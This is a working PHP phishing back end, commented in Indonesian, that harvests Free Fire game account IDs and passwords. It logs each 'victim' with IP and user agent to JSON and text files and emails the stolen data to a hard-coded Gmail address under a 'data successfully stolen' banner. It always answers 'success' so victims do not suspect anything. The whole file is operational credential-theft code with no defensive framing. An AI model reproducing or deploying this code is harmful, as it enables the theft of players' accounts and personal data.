<?php
// ========== KONFIGURASI - GANTI DENGAN EMAIL KAMU! ==========
$email_tujuan = "sefastock01@gmail.com"; // <-- GANTI INI DENGAN EMAIL REAL KAMU!
$password_email = ""; // Kosongkan jika pakai mail() biasa
// ============================================================

// Buat folder logs kalau belum ada
if(!is_dir('logs')) {
    mkdir('logs', 0755);
}

// Tangkap semua data
$ff_id = isset($_POST['ff_id']) ? $_POST['ff_id'] : 'Tidak ada';
$password = isset($_POST['password']) ? $_POST['password'] : 'Tidak ada';
$server = isset($_POST['server']) ? $_POST['server'] : 'Tidak ada';
$platform = isset($_POST['platform']) ? $_POST['platform'] : 'Tidak ada';
$ip = isset($_POST['ip']) ? $_POST['ip'] : $_SERVER['REMOTE_ADDR'];
$user_agent = isset($_POST['user_agent']) ? $_POST['user_agent'] : $_SERVER['HTTP_USER_AGENT'];
$timestamp = isset($_POST['timestamp']) ? $_POST['timestamp'] : date('Y-m-d H:i:s');

// Data lengkap
$data = [
    'waktu' => $timestamp,
    'ff_id' => $ff_id,
    'password' => $password,
    'server' => $server,
    'platform' => $platform,
    'ip' => $ip,
    'user_agent' => $user_agent,
    'referer' => isset($_SERVER['HTTP_REFERER']) ? $_SERVER['HTTP_REFERER'] : 'Direct'
];

// Simpan ke file JSON
$log_file = 'logs/ff_log_' . date('Y-m-d') . '.json';
$existing = file_exists($log_file) ? json_decode(file_get_contents($log_file), true) : [];
$existing[] = $data;
file_put_contents($log_file, json_encode($existing, JSON_PRETTY_PRINT));

// Simpan juga ke file TXT simple biat gampang dibaca
$txt_log = "========== NEW VICTIM ==========\n";
$txt_log .= "Waktu: $timestamp\n";
$txt_log .= "ID Free Fire: $ff_id\n";
$txt_log .= "Password: $password\n";
$txt_log .= "Server: $server\n";
$txt_log .= "Platform: $platform\n";
$txt_log .= "IP Korban: $ip\n";
$txt_log .= "User Agent: $user_agent\n";
$txt_log .= "Referer: " . ($data['referer']) . "\n";
$txt_log .= "================================\n\n";
file_put_contents('logs/all_victims.txt', $txt_log, FILE_APPEND);

// Kirim email notifikasi
$subject = "🎯 NEW FREE FIRE VICTIM! 🎯 - " . date('H:i:s');

$message = "
<html>
<head>
    <title>Data Curian Free Fire</title>
    <style>
        body { font-family: Arial, sans-serif; }
        .box { border: 2px solid #ff6b35; padding: 16px; border-radius: 12px; background: #1a1a2e; color: white; }
        h1 { color: #ff6b35; }
        table { width: 100%; border-collapse: collapse; }
        td { padding: 10px; border-bottom: 1px solid #333; }
        .label { font-weight: bold; color: #ff6b35; }
        .value { color: #fff; }
        .warning { color: #ff4444; font-size: 12px; margin-top: 16px; }
    </style>
</head>
<body>
    <div class='box'>
        <h1>🔥 DATA BERHASIL DICURI! 🔥</h1>
        <h2>🎮 FREE FIRE ACCOUNT</h2>
        <table>
            <tr><td class='label'>⏰ Waktu:</td><td class='value'>$timestamp</td></tr>
            <tr><td class='label'>🎮 ID Free Fire:</td><td class='value'><b style='color:#4caf50'>$ff_id</b></td></tr>
            <tr><td class='label'>🔑 Password:</td><td class='value'><b style='color:#ff4444'>$password</b></td></tr>
            <tr><td class='label'>🌍 Server:</td><td class='value'>$server</td></tr>
            <tr><td class='label'>📱 Platform:</td><td class='value'>$platform</td></tr>
            <tr><td class='label'>📡 IP Address:</td><td class='value'>$ip</td></tr>
            <tr><td class='label'>💻 User Agent:</td><td class='value' style='font-size:11px'>$user_agent</td></tr>
        </table>
        <div class='warning'>
            ⚠️ Simpan data ini dengan aman! ⚠️<br>
            Total korban: " . count($existing) . "
        </div>
    </div>
</body>
</html>
";

$headers = "MIME-Version: 1.0\r\n";
$headers .= "Content-type:text/html;charset=UTF-8\r\n";
$headers .= "From: FreeFirePhishing@neonara.com\r\n";
$headers .= "X-Mailer: PHP/" . phpversion();

// Kirim email
if(mail($email_tujuan, $subject, $message, $headers)) {
    echo "success";
} else {
    // Fallback: simpan error
    file_put_contents('logs/mail_error.txt', date('Y-m-d H:i:s') . " - Gagal kirim email\n", FILE_APPEND);
    echo "success"; // Tetap balas success biar korban gak curiga
}
?>